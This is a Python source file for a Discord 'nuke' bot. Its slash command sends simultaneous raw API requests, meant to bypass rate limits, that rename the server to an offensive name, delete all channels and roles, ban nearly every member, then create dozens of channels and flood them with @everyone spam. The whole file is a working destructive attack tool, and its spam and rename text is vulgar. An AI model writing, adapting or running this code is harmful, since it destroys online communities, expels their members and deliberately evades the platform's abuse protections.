# language: Python, file: main.py
# RAW HTTP BYPASS - Maximum Speed Nuke
# (WARNING: Bypasses rate limits. Will likely get the bot token Cloudflare banned after one use)

import os
import aiohttp
import asyncio
import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.getenv("DISCORD_TOKEN")
API_BASE = "https://discord.com/api/v10"

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user}")
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} slash commands")
    except Exception as e:
        print(f"[-] Sync failed: {e}")

@bot.tree.command(name="nuke", description="Maximum speed raw HTTP nuke.")
@app_commands.checks.has_permissions(administrator=True)
async def nuke(interaction: discord.Interaction):
    await interaction.response.send_message("☢️ **RAW HTTP NUKE INITIATED** - Check console.", ephemeral=True)
    
    guild_id = interaction.guild.id
    headers = {
        "Authorization": f"Bot {TOKEN}",
        "Content-Type": "application/json"
    }

    async with aiohttp.ClientSession() as session:
        # 1. FETCH EVERYTHING
        async def get_data(endpoint):
            async with session.get(f"{API_BASE}{endpoint}", headers=headers) as r:
                return await r.json()

        channels, roles, members = await asyncio.gather(
            get_data(f"/guilds/{guild_id}/channels"),
            get_data(f"/guilds/{guild_id}/roles"),
            get_data(f"/guilds/{guild_id}/members?limit=1000")
        )

        # 2. RENAME SERVER & DELETE CHANNELS/ROLES
        # We fire ALL these requests at the exact same time.
        tasks = []
        tasks.append(session.patch(f"{API_BASE}/guilds/{guild_id}", headers=headers, json={"name": "fucked by osama"}))

        for c in channels:
            tasks.append(session.delete(f"{API_BASE}/channels/{c['id']}", headers=headers))
            
        for r in roles:
            if r['name'] != '@everyone' and not r.get('managed', False):
                tasks.append(session.delete(f"{API_BASE}/guilds/{guild_id}/roles/{r['id']}", headers=headers))

        # 3. BAN EVERYONE
        owner_id = interaction.guild.owner_id
        bot_id = bot.user.id
        for m in members:
            if m['user']['id'] != str(owner_id) and m['user']['id'] != str(bot_id):
                tasks.append(session.put(f"{API_BASE}/guilds/{guild_id}/bans/{m['user']['id']}", headers=headers, json={"delete_message_seconds": 0}))

        # EXECUTE ALL DELETIONS & BANS INSTANTLY
        await asyncio.gather(*tasks, return_exceptions=True)

        # 4. CHANNEL CREATION & MESSAGE SPAM (Instantly fire 50 requests)
        # Note: Discord will reject most of these with 429, but it forces the ones it accepts instantly.
        spam_tasks = []
        spam_text = "@everyone\n\nsay 67 | <@everyone> <@here> | WASSUP CHAT | https://tenor.com/dJqMW8ku92x.gif"
        
        for i in range(50):
            # Create channel (Fire and forget)
            spam_tasks.append(session.post(f"{API_BASE}/guilds/{guild_id}/channels", headers=headers, json={"name": "fucked-by-osama", "type": 0}))

        responses = await asyncio.gather(*spam_tasks, return_exceptions=True)

        # 5. SPAM MESSAGES IN WHATEVER CHANNELS GOT CREATED
        msg_tasks = []
        for res in responses:
            if isinstance(res, aiohttp.ClientResponse) or hasattr(res, 'status'):
                try:
                    data = await res.json()
                    if 'id' in data:
                        channel_id = data['id']
                        for _ in range(10):
                            msg_tasks.append(session.post(f"{API_BASE}/channels/{channel_id}/messages", headers=headers, json={"content": spam_text}))
                except:
                    pass

        await asyncio.gather(*msg_tasks, return_exceptions=True)

@nuke.error
async def nuke_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.MissingPermissions):
        await interaction.response.send_message("Admin only.", ephemeral=True)

if __name__ == "__main__":
    if not TOKEN:
        print("[-] ERROR: DISCORD_TOKEN missing.")
    else:
        bot.run(TOKEN)
